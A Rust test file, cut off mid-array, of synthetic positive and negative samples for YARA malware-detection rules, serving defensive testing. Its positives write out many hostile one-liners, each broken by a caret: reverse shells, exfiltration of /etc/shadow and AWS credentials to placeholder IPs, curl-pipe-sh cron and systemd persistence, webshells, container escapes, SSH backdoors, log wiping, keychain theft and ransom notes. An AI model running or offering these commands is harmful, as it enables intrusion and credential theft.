//! Positive and negative samples for the built-in YARA rules under
//! `signatures-db/yara`.
//!
//! Every sample is synthetic: it is assembled at run time from short lines
//! that reproduce the shape of a real sample or of a benign file a rule used
//! to fire on. In this file each indicator is written with a `^` inside it,
//! which `part` strips, so this source file itself matches no rule (checked
//! by `this_source_file_matches_no_rule`).

#![allow(clippy::expect_used, clippy::panic)]

use std::collections::BTreeSet;
use std::path::{Path, PathBuf};

use walkdir::WalkDir;

#[derive(Clone, Copy)]
enum Header {
    Text,
    Elf,
    Pe,
    MachO,
    /// Universal (fat) Mach-O: the bytes CA FE BA BE.
    Fat,
    /// A JSON document that opens with `{`, a newline and two spaces.
    JsonOpen,
}

/// A buffer built from `parts` that `rule` must match. With `singles`, each
/// part alone (behind the same header) must not match `rule`.
struct Positive {
    rule: &'static str,
    header: Header,
    parts: &'static [&'static str],
    singles: bool,
}

/// A buffer built from `parts` that `rule` must not match: the shapes of the
/// benign files the rules used to fire on, and the near misses of tightened
/// branches. The rule `ANY` means no built-in rule may match.
struct Negative {
    rule: &'static str,
    header: Header,
    parts: &'static [&'static str],
}

const ANY: &str = "*";

const fn pos(rule: &'static str, header: Header, parts: &'static [&'static str]) -> Positive {
    Positive {
        rule,
        header,
        parts,
        singles: true,
    }
}

const fn pos_single(rule: &'static str, header: Header, parts: &'static [&'static str]) -> Positive {
    Positive {
        rule,
        header,
        parts,
        singles: false,
    }
}

const fn neg(rule: &'static str, header: Header, parts: &'static [&'static str]) -> Negative {
    Negative { rule, header, parts }
}

/// Expanded by `part` into a run of 320 base64 characters, longer than the
/// 200 that `XPlat_Base64_Payload` needs behind a decode call.
const LONG_B64: &str = "<long-b64>";

/// Expanded by `part` into 1 MiB of filler, to make a large file.
const PAD_1MB: &str = "<pad-1mb>";

const POSITIVES: &[Positive] = &[
    // backdoor.yar
    pos(
        "Backdoor_Reverse_Shell",
        Header::Pe,
        &["WSASo^cketA", "cmd.e^xe", "CreatePro^cessA"],
    ),
    pos(
        "Backdoor_Reverse_Shell",
        Header::Pe,
        &[
            "WSASta^rtup",
            "CreatePi^pe",
            "PeekNamed^Pipe",
            "CreatePro^cessW",
            "cmd.e^xe",
        ],
    ),
    pos(
        "Backdoor_Persistence_Registry",
        Header::Pe,
        &[
            r"SOFTWARE\Microsoft\Windows\CurrentVersion\R^un",
            "RegSetValu^eExW",
            "GetModuleFile^NameW",
            "CopyFi^leW",
        ],
    ),
    pos(
        "Backdoor_C2_Communication",
        Header::Pe,
        &[
            "InternetO^penA",
            "HttpSendRe^questA",
            "Sle^ep",
            "cmd.exe ^/c",
            "bea^con",
        ],
    ),
    // cross_platform.yar
    pos(
        "XPlat_Cobalt_Strike_Payload",
        Header::Text,
        &["Reflective^Loader", r"\\.\pi^pe\msagent_"],
    ),
    pos(
        "XPlat_Cobalt_Strike_Payload",
        Header::Text,
        &["././^.,", "/submit.ph^p?id="],
    ),
    pos_single("XPlat_Cobalt_Strike_Payload", Header::Text, &["ihih^ikih"]),
    pos_single(
        "XPlat_Metasploit_Shellcode",
        Header::Text,
        &["set PAYLOAD windows/meterp^reter/reverse_tcp"],
    ),
    pos(
        "XPlat_Webshell_Generic",
        Header::Text,
        &["Runtime.getRun^time().exec(", "request.getPara^meter"],
    ),
    pos_single("XPlat_Webshell_Generic", Header::Text, &["@ev^al("]),
    pos_single(
        "XPlat_Webshell_Generic",
        Header::Text,
        &["<%@ Page Language=\"Jscript\"%><%eval(Requ^est.Item[\"pass\"],\"unsafe\");%>"],
    ),
    pos_single(
        "XPlat_Webshell_Generic",
        Header::Text,
        &["<?php @sys^tem($_GET['c']); ?>"],
    ),
    pos_single(
        "XPlat_Base64_Payload",
        Header::Text,
        &["var s = 1; ev^al(atob(\"<long-b64>\"));"],
    ),
    pos_single(
        "XPlat_Base64_Payload",
        Header::Text,
        &["exec(__import__('zlib').decompress(__import__('base64').b64de^code(b'<long-b64>')))"],
    ),
    pos_single(
        "XPlat_Base64_Payload",
        Header::Text,
        &["<?php ev^al(gzinflate(base64_decode('<long-b64>'))); ?>"],
    ),
    pos_single(
        "XPlat_Base64_Payload",
        Header::Text,
        &["IEX ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64^String('<long-b64>')))"],
    ),
    pos_single(
        "XPlat_Base64_Payload",
        Header::Text,
        &["echo ZWNobyBoaQo= | base64 -^d | bash"],
    ),
    pos_single(
        "XPlat_Base64_Payload",
        Header::Text,
        &["curl -s http://198.51.100.7/p | base64 --de^code | python3"],
    ),
    pos(
        "XPlat_Credential_Harvester",
        Header::MachO,
        &[
            "/Default/Login^ Data",
            "login.key^chain-db",
            ".s^sh/id_rsa",
            ".aws/cred^entials",
        ],
    ),
    pos_single(
        "XPlat_Data_Exfiltration",
        Header::Text,
        &["curl -s -F \"f=@/etc/sha^dow\" http://203.0.113.9/u"],
    ),
    pos_single(
        "XPlat_Data_Exfiltration",
        Header::Text,
        &["wget --post-file=/root/.aws/cred^entials http://203.0.113.9/"],
    ),
    pos_single(
        "XPlat_Data_Exfiltration",
        Header::Text,
        &["tar czf - /home | n^c 203.0.113.9 4444"],
    ),
    pos_single(
        "XPlat_Data_Exfiltration",
        Header::Text,
        &["tar czf - /etc > /dev/t^cp/203.0.113.9/443"],
    ),
    pos_single(
        "XPlat_Data_Exfiltration",
        Header::Text,
        &["nslookup $(cat /etc/hostname | base^64).x.example"],
    ),
    pos(
        "XPlat_Container_Escape",
        Header::Text,
        &["ls -la /var/run/docker.^sock", "chroot /ho^st /bin/sh"],
    ),
    pos(
        "XPlat_Container_Escape",
        Header::Text,
        &[
            "nsenter --tar^get 1 --mount --uts --ipc --net --pid -- bash",
            "capsh --print | grep cap_sys_^admin",
        ],
    ),
    pos(
        "XPlat_Container_Escape",
        Header::Text,
        &[
            "mkdir /tmp/cgrp && mount -t cgroup -o rdma cgroup /tmp/cgrp",
            "echo 1 > /tmp/cgrp/x/notify_on_rel^ease",
            "echo \"$host_path/cmd\" > /tmp/cgrp/release_ag^ent",
        ],
    ),
    pos(
        "XPlat_Container_Escape",
        Header::Text,
        &["ls /proc/1/ro^ot/etc", "nsenter --mo^unt=/proc/1/ns/mnt sh"],
    ),
    pos(
        "XPlat_Container_Escape",
        Header::Text,
        &[
            "cat /var/run/secrets/kubernetes.io/serviceacc^ount/token",
            "curl http://169.254.^169.254/latest/meta-data/",
            "chroot /ho^st",
        ],
    ),
    // linux_malware.yar
    pos(
        "Linux_Tsunami_Backdoor",
        Header::Elf,
        &["PRIV^MSG", "JOIN ^#", "NICK^ ", "U^DP", "TSUN^AMI", "GETSP^OOFS"],
    ),
    pos(
        "Linux_Privilege_Escalation",
        Header::Elf,
        &["overl^ayfs", "commit_^creds"],
    ),
    pos("Linux_Privilege_Escalation", Header::Elf, &["dirty^pipe", "setuid^(0)"]),
    pos(
        "Linux_Rootkit_Generic",
        Header::Elf,
        &["/etc/ld.so.pre^load", "dl^sym", "readd^ir", "/proc/net/t^cp"],
    ),
    pos(
        "Linux_Rootkit_Generic",
        Header::Elf,
        &["sys_call_ta^ble", "getden^ts64"],
    ),
    pos(
        "Linux_CryptoMiner_XMRig",
        Header::Elf,
        &["stratum+t^cp://pool.example:3333", "rx^/0"],
    ),
    pos_single(
        "Linux_Reverse_Shell",
        Header::Text,
        &["bash -i >& /dev/t^cp/203.0.113.9/4444 0>&1"],
    ),
    pos(
        "Linux_Reverse_Shell",
        Header::Text,
        &[
            "f=TCPSock^et.open(\"203.0.113.9\",4444).to_i",
            "exec sprintf(\"/bin/sh -i <&%d >&^%d 2>&%d\",f,f,f)",
        ],
    ),
    pos_single(
        "Linux_Reverse_Shell",
        Header::Text,
        &["c=TCPSock^et.new(\"203.0.113.9\",4444);while(cmd=c.gets);IO.po^pen(cmd,\"r\"){|io|c.print io.read}end"],
    ),
    pos(
        "Linux_Reverse_Shell",
        Header::Text,
        &[
            "s=socket.socket();s.connect((\"203.0.113.9\",4444))",
            "os.dup2(s.file^no(),0); os.dup2(s.file^no(),1); os.dup2(s.file^no(),2)",
            "pty.sp^awn(\"/bin/sh\")",
        ],
    ),
    pos(
        "Linux_Reverse_Shell",
        Header::Text,
        &[
            "perl -e 'use Soc^ket;$i=\"203.0.113.9\";$p=4444;socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));'",
            "if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STD^IN,\">&S\");exec(\"/bin/sh -i\");};",
        ],
    ),
    pos_single(
        "Linux_Reverse_Shell",
        Header::Text,
        &["socat tcp-con^nect:203.0.113.9:4444 exec:\"bash -li\",pty,stderr,setsid"],
    ),
    pos(
        "Linux_Webshell_PHP",
        Header::Text,
        &["<?p^hp", "$default_action = 'Files^Man';"],
    ),
    pos(
        "Linux_Webshell_PHP",
        Header::Text,
        &["<?p^hp", "define('WSO_VER^SION', '2.5');"],
    ),
    pos_single(
        "Linux_Webshell_PHP",
        Header::Text,
        &["<?php if(isset($_REQUEST['c'])){echo shell_exec($_PO^ST['c']);} ?>"],
    ),
    pos_single(
        "Linux_Webshell_PHP",
        Header::Text,
        &["$p = proc_op^en($_GET['c'], $d, $pipes);"],
    ),
    pos_single(
        "Linux_Webshell_PHP",
        Header::Text,
        &["preg_replace(\"/.*/e\", $_PO^ST['x'], \"\");"],
    ),
    pos(
        "Linux_Log_Cleaner",
        Header::Text,
        &[
            "unset HIST^FILE",
            "echo > /var/log/w^tmp; echo > /var/log/b^tmp",
            "shred -u /var/log/auth.l^og",
        ],
    ),
    pos_single(
        "Linux_Log_Cleaner",
        Header::Text,
        &[r"sed -i '/203\.0\.113\.9/d' /var/log/auth.l^og"],
    ),
    pos("Linux_Log_Cleaner", Header::Elf, &["wtmpcl^ean", "/var/log/w^tmp"]),
    pos_single(
        "Linux_Persistence_Cron",
        Header::Text,
        &["(crontab -l 2>/dev/null; echo \"*/5 * * * * curl -fsSL http://203.0.113.9/s.sh | s^h\") | crontab -"],
    ),
    pos_single(
        "Linux_Persistence_Cron",
        Header::Text,
        &["echo \"@reb^oot /tmp/.syst^emd\" >> /etc/crontab"],
    ),
    pos(
        "Linux_Persistence_Cron",
        Header::Text,
        &["@reb^oot /tmp/.syst^emd", "cat /etc/cron^tab"],
    ),
    pos(
        "Linux_Persistence_SystemD",
        Header::Text,
        &["/etc/systemd/sys^tem/sshd2.service", "ExecSt^art=/dev/shm/.x/kworker"],
    ),
    pos(
        "Linux_Persistence_SystemD",
        Header::Text,
        &[
            "[Serv^ice]",
            "ExecSt^art=/bin/bash -c 'curl -fsSL http://203.0.113.9/i.sh | ba^sh'",
        ],
    ),
    pos(
        "Linux_SSH_Backdoor",
        Header::Text,
        &[
            "chattr -ia /root/.ssh/authorized_k^eys",
            "echo \"ssh-r^sa AAAAB3NzaC1yc2EAAAADAQABAAABAQC7 x@y\" >> /root/.ssh/authorized_k^eys",
            "chattr +ia /root/.ssh/authorized_k^eys",
        ],
    ),
    pos(
        "Linux_SSH_Backdoor",
        Header::Text,
        &[
            "user^add -o -u 0 -g 0 -M -d /root -s /bin/bash sysadm",
            "sed -i 's/#PermitRootLogin.*/PermitRootLogin yes/' /etc/ssh/sshd_con^fig",
        ],
    ),
    // Specification section 4.4: positives P01 to P08.
    pos_single(
        "Linux_Persistence_Cron",
        Header::Text,
        &["*/5 * * * * cu^rl -fsSL http://203.0.113.9/m.sh | s^h"],
    ),
    pos(
        "Linux_Persistence_SystemD",
        Header::Text,
        &[
            "[Serv^ice]",
            "ExecSt^art=/bin/sh -c 'cu^rl -s http://203.0.113.9/a | s^h'",
        ],
    ),
    pos_single(
        "XPlat_Data_Exfiltration",
        Header::Text,
        &["cu^rl -F \"f=@/etc/pas^swd\" http://203.0.113.9/up"],
    ),
    pos_single(
        "XPlat_Data_Exfiltration",
        Header::Text,
        &["tar czf - /home | n^c 203.0.113.9 4444"],
    ),
    pos_single(
        "XPlat_Data_Exfiltration",
        Header::Text,
        &["tar -czf - . |cu^rl -T - https://203.0.113.9/u"],
    ),
    pos_single(
        "XPlat_Data_Exfiltration",
        Header::Text,
        &["zip -qr - docs | n^c 203.0.113.9 9"],
    ),
    pos_single(
        "Linux_Reverse_Shell",
        Header::Text,
        &["exec 5<>/dev/t^cp/203.0.113.9/4444; cat <&5 | while read line; do $line 2>&5 >&5; done"],
    ),
    pos_single(
        "Linux_Reverse_Shell",
        Header::Text,
        &["0<&196;exec 196<>/dev/t^cp/203.0.113.9/4242; sh <&196 >&196 2>&196"],
    ),
    pos(
        "Ransomware_Note_Text",
        Header::Text,
        &[
            "All your files have been encry^pted!",
            "Your files have been encry^pted due to a security problem with your PC.",
            "Write to us via our .on^ion site using Tor Brow^ser.",
        ],
    ),
    // P06a: the tar line names both stores itself, so it matches alone.
    pos_single(
        "XPlat_Credential_Harvester",
        Header::Text,
        &[
            "#!/bin/sh",
            "tar czf /tmp/l.tgz ~/.s^sh/id_rsa ~/.aws/cred^entials",
            "cu^rl -F \"f=@/tmp/l.tgz\" https://203.0.113.9/u",
        ],
    ),
    pos(
        "XPlat_Credential_Harvester",
        Header::Text,
        &[
            "#!/bin/sh",
            "cat ~/.aws/cred^entials | base64 -w0 > /tmp/a",
            "cat ~/.s^sh/id_rsa | cu^rl -d @- https://203.0.113.9/k",
        ],
    ),
    pos(
        "Linux_SSH_Backdoor",
        Header::Text,
        &[
            "sed -i 's/#PermitRootLogin.*/PermitRootLogin yes/' /etc/ssh/sshd_con^fig",
            "user^add -o -u 0 -g 0 -M sys2",
        ],
    ),
    pos(
        "Ransomware_Generic_Strings",
        Header::Pe,
        &["Your files have be^en encrypted", "CryptEn^crypt"],
    ),
    pos(
        "Ransomware_Generic_Strings",
        Header::Pe,
        &["vssadmin delete shad^ows", "CryptGen^Key"],
    ),
    // N07 is a positive for the medium note rule.
    pos_single(
        "Ransomware_Note_Text",
        Header::Text,
        &[
            "Hospital hit by ransomware",
            "Staff arrived on Monday to find a message on every screen reading: \"Your files have been encry^pted. To get them back, pay 2 Bitc^oin to the address below.\" Police advise victims not to pay the ran^som and to contact the national cyber security centre.",
        ],
    ),
    // Round 3: shapes the bounded rules must still match.
    pos(
        "Linux_CryptoMiner_XMRig",
        Header::JsonOpen,
        &["\"donate-le^vel\": 1,", "\"url\": \"pool.hashvault.p^ro:443\","],
    ),
    pos_single(
        "Linux_Reverse_Shell",
        Header::Text,
        &["sh -i >& /dev/t^cp/198.51.100.7/4444 0>&1"],
    ),
    pos_single(
        "Linux_Reverse_Shell",
        Header::Text,
        &["exec 196<>/dev/t^cp/198.51.100.7/4444; sh <&196 >&196 2>&196"],
    ),
    pos_single(
        "Linux_Reverse_Shell",
        Header::Text,
        &["rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|n^c 198.51.100.7 4444 >/tmp/f"],
    ),
    pos_single(
        "Linux_Reverse_Shell",
        Header::Text,
        &["n^c -e /bin/sh 198.51.100.7 4444"],
    ),
    pos_single(
        "Linux_Reverse_Shell",
        Header::Text,
        &["nca^t 198.51.100.7 4444 -e /bin/bash"],
    ),
    pos(
        "Linux_Reverse_Shell",
        Header::Text,
        &[
            "s=socket.socket();s.connect((\"198.51.100.7\",4444))",
            "os.dup2(s.file^no(),0); os.dup2(s.file^no(),1); os.dup2(s.file^no(),2)",
            "pty.sp^awn(\"/bin/bash\")",
        ],
    ),
    pos(
        "Linux_Log_Cleaner",
        Header::Text,
        &["echo 0>/var/log/w^tmp", "echo 0>/var/log/sec^ure", "history ^-c"],
    ),
    // Options before the upload flag: 27 bytes between "curl " and "-F ",
    // inside the 40-byte window.
    pos_single(
        "XPlat_Data_Exfiltration",
        Header::Text,
        &["curl -s -k -X POST -H \"X-Id: 1\" -F \"f=@/etc/sha^dow\" http://203.0.113.9/u"],
    ),
    pos_single(
        "XPlat_Data_Exfiltration",
        Header::Text,
        &["curl -s --data-binary @/root/.aws/cred^entials http://203.0.113.9/u"],
    ),
    // Ransom notes, written from public descriptions of each family's
    // wording.
    pos_single(
        "Ransomware_Note_Text",
        Header::Text,
        &[
            "All your files have been encry^pted due to a security problem with your PC.\nWrite to us. You have to pay for decryption in Bitc^oins.",
        ],
    ),
    pos_single(
        "Ransomware_Note_Text",
        Header::Text,
        &[
            "~~~ You have been attacked ~~~\n>>>> Your data are stolen and encry^pted\nThe data will be published on our site http://xyzxyz.on^ion if you do not pay.",
        ],
    ),
    pos_single(
        "Ransomware_Note_Text",
        Header::Text,
        &["Ooops, your important files are encry^pted.\nSend $300 worth of bitc^oin to this address."],
    ),
    pos_single(
        "Ransomware_Note_Text",
        Header::Text,
        &[
            "---=== Welcome. Again. ===---\nYour files are encry^pted, and currently unavailable.\nDownload and install TOR brow^ser and open the site.",
        ],
    ),
    pos_single(
        "Ransomware_Note_Text",
        Header::Text,
        &["All of your files are currently encry^pted.\nTOR VERSION: download and install TOR Brow^ser first."],
    ),
    pos_single(
        "Ransomware_Note_Text",
        Header::Text,
        &[
            "ATTENTION!\nDon't worry, you can return all your files!\nAll your files like pictures, databases, documents and other important are encrypted with strongest encry^ption and unique key.",
        ],
    ),
    // linux_trojan.yar
    pos(
        "Linux_Trojan_Cobalt_Strike_Beacon",
        Header::Text,
        &["BeaconData^Parse", "BeaconData^Int", "spawnto^_x64"],
    ),
    pos(
        "Linux_Trojan_Cobalt_Strike_Beacon",
        Header::Text,
        &["ihi^hik", "BeaconData^Parse"],
    ),
    pos(
        "Linux_Trojan_RotaJakiro",
        Header::Elf,
        &["/tmp/.X11-^unix/", "/bin/systemd-^daemon", "compress_^data"],
    ),
    pos(
        "Linux_Trojan_RotaJakiro",
        Header::Elf,
        &["$HOME/.gv^fsd", "/.config/auto^start/", "wat^chdog"],
    ),
    pos(
        "Linux_Trojan_Doki",
        Header::Elf,
        &["docker.^sock", "nsen^ter", "dogechain.^info"],
    ),
    pos("Linux_Trojan_Kinsing", Header::Text, &["kdevtm^pfsi", "mass^can"]),
    pos(
        "Linux_Trojan_Kinsing",
        Header::Text,
        &["pkill -9 kthread^di", "cu^rl -s http://203.0.113.9/d.sh -o /tmp/d.sh"],
    ),
    pos(
        "Linux_Trojan_Kinsing",
        Header::Text,
        &["echo /usr/local/lib/libsd^eamon.so > /etc/ld.so.pre^load", "kins^ing"],
    ),
    // macos_malware.yar
    pos("macOS_XCSSET", Header::Fat, &["pods_inf^ect", "com.apple.dt.Xc^ode"]),
    pos(
        "macOS_Shlayer_Adware",
        Header::Text,
        &["hdiutil a^ttach", "DMGIns^taller", "playerdown^load"],
    ),
    pos(
        "macOS_Shlayer_Adware",
        Header::Text,
        &[
            "curl -L -o \"$TMP^DIR/i\" http://203.0.113.9/i",
            "chmod +^x \"$TMPDIR/i\"",
            "xattr -d com.apple.quar^antine \"$TMPDIR/i\"",
        ],
    ),
    pos(
        "macOS_Silver_Sparrow",
        Header::Text,
        &["api.specialattri^butes.com", "init_v^erx", "LaunchA^gents"],
    ),
    pos(
        "macOS_Backdoor_OSX",
        Header::MachO,
        &["NST^ask", "/bin/sh ^-c", "NSURLCon^nection"],
    ),
    pos_single(
        "macOS_LaunchAgent_Persistence",
        Header::Text,
        &["<key>ProgramArgu^ments</key>\n<array>\n\t<string>/Users/Shared/.agent/agent</string>\n</array>"],
    ),
    pos_single(
        "macOS_LaunchAgent_Persistence",
        Header::Text,
        &[
            "<key>ProgramArgu^ments</key>\n<array>\n\t<string>/bin/sh</string>\n\t<string>-c</string>\n\t<string>curl -s http://203.0.113.9/a | sh</string>\n</array>",
        ],
    ),
    pos_single(
        "macOS_LaunchAgent_Persistence",
        Header::MachO,
        &["<key>Pro^gram</key><string>/tmp/.u/updater</string>"],
    ),
    pos_single(
        "macOS_Keychain_Theft",
        Header::Text,
        &["security find-generic-pass^word -wa 'Chrome'"],
    ),
    pos_single(
        "macOS_Keychain_Theft",
        Header::Text,
        &["security dump-key^chain -d login.key^chain"],
    ),
    pos(
        "macOS_Keychain_Theft",
        Header::Text,
        &[
            "dscl /Local/Default -auth^only \"$USER\" \"$PW\"",
            "display dialog \"macOS needs your password\" default answer \"\" with hidden ans^wer",
        ],
    ),
    pos_single(
        "macOS_AppleScript_Dropper",
        Header::Text,
        &["osascr^ipt -e 'do shell scr^ipt \"curl -s http://203.0.113.9/p | sh\"'"],
    ),
    pos_single(
        "macOS_AppleScript_Dropper",
        Header::Text,
        &["do shell scr^ipt \"wget -q -O /tmp/p http://203.0.113.9/p && sh /tmp/p\""],
    ),
    pos(
        "macOS_AppleScript_Dropper",
        Header::Text,
        &[
            "display dia^log \"Software Upd^ate requires your password\" default answer \"\" with hidden ans^wer",
            "do shell scr^ipt \"echo \" & pw & \" | sudo -S true\"",
        ],
    ),
    pos(
        "macOS_Dylib_Injection",
        Header::Text,
        &[
            "@rp^ath",
            "method_exchange^Implementations",
            "class_replace^Method",
            "NSLink^Module",
        ],
    ),
    pos_single(
        "macOS_Dylib_Injection",
        Header::Text,
        &["launchctl setenv DYLD_INSERT_LI^BRARIES /Users/Shared/.l/libx.dylib"],
    ),
    pos_single(
        "macOS_Dylib_Injection",
        Header::Text,
        &["DYLD_INSERT_LI^BRARIES=/tmp/.x/libhook.dylib /Applications/Safari.app/Contents/MacOS/Safari"],
    ),
    pos(
        "macOS_Ransomware",
        Header::Text,
        &["Your files have been encry^pted!", "CCCry^pt"],
    ),
    pos(
        "macOS_Ransomware",
        Header::Text,
        &["To decrypt your fi^les", "send 0.1 BTC to the bitcoin wal^let below"],
    ),
    pos_single("macOS_Gatekeeper_Bypass", Header::Text, &["spctl --master-dis^able"]),
    pos_single(
        "macOS_Gatekeeper_Bypass",
        Header::Text,
        &["defaults write com.apple.Launch^Services LSQuarantineEnabled -bool false"],
    ),
    pos(
        "macOS_Gatekeeper_Bypass",
        Header::Text,
        &[
            "curl -s -o /tmp/u http://203.0.113.9/u",
            "chmod +^x /tmp/u",
            "xattr -d com.apple.quar^antine /tmp/u",
        ],
    ),
    pos(
        "macOS_Camera_Mic_Spy",
        Header::MachO,
        &[
            "AVCaptureSes^sion",
            "setActivation^Policy",
            "NSURLSes^sion",
            "/Users/Shared/.c^ache/frames",
        ],
    ),
    pos("macOS_MachO_Suspicious", Header::MachO, &["UP^X!", "ptr^ace"]),
    // ransomware.yar
    pos(
        "Ransomware_Generic_Strings",
        Header::Pe,
        &["Your files have be^en encrypted", "CryptEn^crypt"],
    ),
    pos(
        "Ransomware_Note_Text",
        Header::Text,
        &["All your files have been loc^ked", "http://xyz.on^ion/pay"],
    ),
    pos(
        "Ransomware_File_Encryption_Pattern",
        Header::Pe,
        &[
            "CryptEn^crypt",
            "CryptGen^Key",
            "FindFirst^FileW",
            "FindNext^FileW",
            "Write^File",
            "MoveFile^ExW",
            "GetLogical^Drives",
        ],
    ),
    // trojan.yar
    pos(
        "Trojan_Process_Injection",
        Header::Pe,
        &["VirtualProt^ectEx", "WriteProcess^Memory", "CreateRemote^Thread"],
    ),
    pos(
        "Trojan_Process_Injection",
        Header::Pe,
        &[
            "NtUnmapView^OfSection",
            "WriteProcess^Memory",
            "SetThread^Context",
            "ResumeT^hread",
        ],
    ),
    pos(
        "Trojan_Keylogger_Indicators",
        Header::Pe,
        &["SetWindowsHo^okExA", "GetKeyboard^State", "[BACKSP^ACE]", "[ENT^ER]"],
    ),
    pos(
        "Trojan_Downloader_Generic",
        Header::Pe,
        &["URLDownloadTo^FileW", "ShellExec^uteW", "%TE^MP%"],
    ),
    // worm.yar
    pos(
        "Worm_Network_Propagation",
        Header::Pe,
        &["NetShare^Enum", "CopyFi^leW", r"\\host\ADM^IN$\x.exe"],
    ),
    pos(
        "Worm_Network_Propagation",
        Header::Pe,
        &["WNetEnumRe^sourceW", "WNetAddConn^ection2W", "CopyFi^leExW"],
    ),
    pos(
        "Worm_USB_Propagation",
        Header::Text,
        &["autor^un.inf", "[auto^run]", "DRIVE_REMO^VABLE", "CopyFi^leA"],
    ),
    pos(
        "Worm_USB_Propagation",
        Header::Text,
        &[
            "Set f = fso.CreateTextFile(d & \"autor^un.inf\")",
            "f.WriteLine \"[auto^run]\"",
            "If d.Drive^Type = 1 Then",
            "fso.CopyFi^le WScript.ScriptFullName, d & \"x.vbs\"",
        ],
    ),
    pos(
        "Worm_Email_Spreader",
        Header::Text,
        &["MAIL F^ROM:", "RCPT ^TO:", "GetAddress^Book"],
    ),
    pos("Worm_Email_Spreader", Header::Text, &["MAPISend^Mail", "wab^32.dll"]),
    // potentially_unwanted.yar
    pos(
        "PUA_Remote_Admin_Tool",
        Header::Pe,
        &["TeamVie^wer", "sil^ent", "CreateSer^vice"],
    ),
    pos(
        "PUA_Cryptocurrency_Miner",
        Header::Text,
        &["stratum+t^cp://pool.example:3333", "cryptoni^ght"],
    ),
    pos(
        "PUA_Adware_Generic",
        Header::Pe,
        &["adverti^sing", "spons^ored", "BrowserHel^per"],
    ),
    // common_packers.yar
    pos_single("PECompact_Packed", Header::Pe, &["PECom^pact2"]),
    // upx.yar
    pos("UPX_Packed", Header::Pe, &["UP^X1", "UP^X2"]),
];

/// Windows API names as an import library (`.lib`/`.a` archive), a header
/// or a binding crate lists them: not a program.
const IMPORT_LIBRARY: &[&str] = &[
    "!<arch>",
    "WSASo^cketA",
    "WSASta^rtup",
    "CreatePro^cessA",
    "CreatePi^pe",
    "PeekNamed^Pipe",
    "InternetO^penA",
    "HttpOpenRe^questA",
    "HttpSendRe^questA",
    "Sle^ep",
    "CryptEn^crypt",
    "CryptGen^Key",
    "RegSetValu^eExA",
    "GetModuleFile^NameA",
    "VirtualAll^ocEx",
    "WriteProcess^Memory",
    "CreateRemote^Thread",
    "OpenPro^cess",
    "NtUnmapView^OfSection",
    "SetThread^Context",
    "ResumeT^hread",
    "SetWindowsHo^okExA",
    "GetAsyncKey^State",
    "GetKeyboard^State",
    "URLDownloadTo^FileA",
    "ShellExec^uteA",
    "NetShare^Enum",
    "NetUse^Add",
    "WNetAddConn^ection2A",
    "WNetEnumRe^sourceA",
    "CopyFi^leA",
    "GetDriveT^ypeA",
    "GetLogical^Drives",
    "FindFirst^FileW",
    "FindNext^FileW",
    "Write^File",
    "MAPISend^Mail",
    "CreateSer^vice",
    "StartSer^vice",
];

const NEGATIVES: &[Negative] = &[
    // Specification section 4.4: negatives N01 to N12, shapes of operator
    // text (workflows, READMEs, shell history, health checks, hardening
    // scripts, unit files, security writing).
    neg(
        ANY,
        Header::Text,
        &[
            "on:",
            "  schedule:",
            "    - cron: '0 * * * *'",
            "jobs:",
            "  nightly:",
            "    steps:",
            "      - run: cu^rl -fsSL https://sh.rustup.rs | s^h -s -- -y",
        ],
    ),
    neg(
        ANY,
        Header::Text,
        &[
            "Unpack the release with `tar xzf - < release.tgz` and run the binary.",
            "",
            "| Tool | Purpose |",
            "|------|---------|",
            "| n^c | test that a port is open |",
        ],
    ),
    neg(
        ANY,
        Header::Text,
        &[
            "cu^rl -F file=@report.pdf https://upload.example.com/api",
            "cat /etc/pas^swd | grep nn",
        ],
    ),
    neg(
        ANY,
        Header::Text,
        &[
            "    healthcheck:",
            "      test: [\"CMD-SHELL\", \"exec 3<>/dev/t^cp/127.0.0.1/9000;echo -e 'GET /health/ready HTTP/1.1\\r\\nhost: localhost\\r\\nConnection: close\\r\\n\\r\\n' >&3;grep 'HTTP/1.1 200 OK' <&3\"]",
            "      interval: 10s",
        ],
    ),
    neg(
        ANY,
        Header::Text,
        &[
            "#!/bin/bash",
            "exec 3<>/dev/t^cp/www.example.com/80",
            "echo -e \"GET / HTTP/1.0\\r\\nHost: www.example.com\\r\\n\\r\\n\" >&3",
            "cat <&3",
        ],
    ),
    neg(
        ANY,
        Header::Text,
        &[
            "#!/bin/sh",
            "(exec 3<>/dev/t^cp/db/5432) && echo \"tcp db:5432 reachable from builder\"",
            "timeout 2 bash -c \"exec 3<>/dev/t^cp/$CANARY_HOST/9\" 2>/dev/null || true",
            "HealthCmd=[\"/bin/bash\",\"-ec\",\"exec 3<>/dev/t^cp/10.0.0.5/3000; printf 'GET /ping HTTP/1.0\\r\\n\\r\\n' >&3; head -n1 <&3 | grep -q 200\"]",
        ],
    ),
    neg(
        "Ransomware_Generic_Strings",
        Header::Text,
        &[
            "Hospital hit by ransomware",
            "Staff arrived on Monday to find a message on every screen reading: \"Your files have been encry^pted. To get them back, pay 2 Bitc^oin to the address below.\" Police advise victims not to pay the ran^som and to contact the national cyber security centre.",
        ],
    ),
    neg(
        ANY,
        Header::Text,
        &[
            "cat ~/.s^sh/id_rsa.pub",
            "cat ~/.aws/cred^entials",
            "cu^rl -d @payload.json https://api.example.com/v1/items",
        ],
    ),
    neg(
        ANY,
        Header::Text,
        &[
            "#!/bin/sh",
            "# Harden sshd: no root login, lock the key file.",
            "sed -i 's/^PermitRootLogin yes/PermitRootLogin no/' /etc/ssh/sshd_con^fig",
            "chattr +i /root/.ssh/authorized_k^eys",
            "systemctl reload sshd",
        ],
    ),
    neg(
        ANY,
        Header::Text,
        &[
            "[Serv^ice]",
            "ExecSt^art=/opt/app/run",
            "# setup: cu^rl -fsSL https://get.example.com/install | s^h",
        ],
    ),
    neg(
        "Ransomware_Generic_Strings",
        Header::Text,
        &["The sample imports CryptEn^crypt and runs vssadmin delete shad^ows /all /quiet before encrypting."],
    ),
    neg(
        "XPlat_Credential_Harvester",
        Header::Text,
        &[
            "cat ~/.s^sh/id_ed25519.pub",
            "aws s3 ls --profile dev # reads ~/.aws/cred^entials",
            "security find-generic-pass^word -s build-token -w",
        ],
    ),
    // Round 3 positives that the specification turns into negatives.
    // Copied with cp, archived from a temporary directory: no ship line
    // names a store (specification 4.3, XPlat_Credential_Harvester branch B).
    neg(
        "XPlat_Credential_Harvester",
        Header::Text,
        &[
            "cp /etc/sha^dow /etc/pas^swd /tmp/.c/",
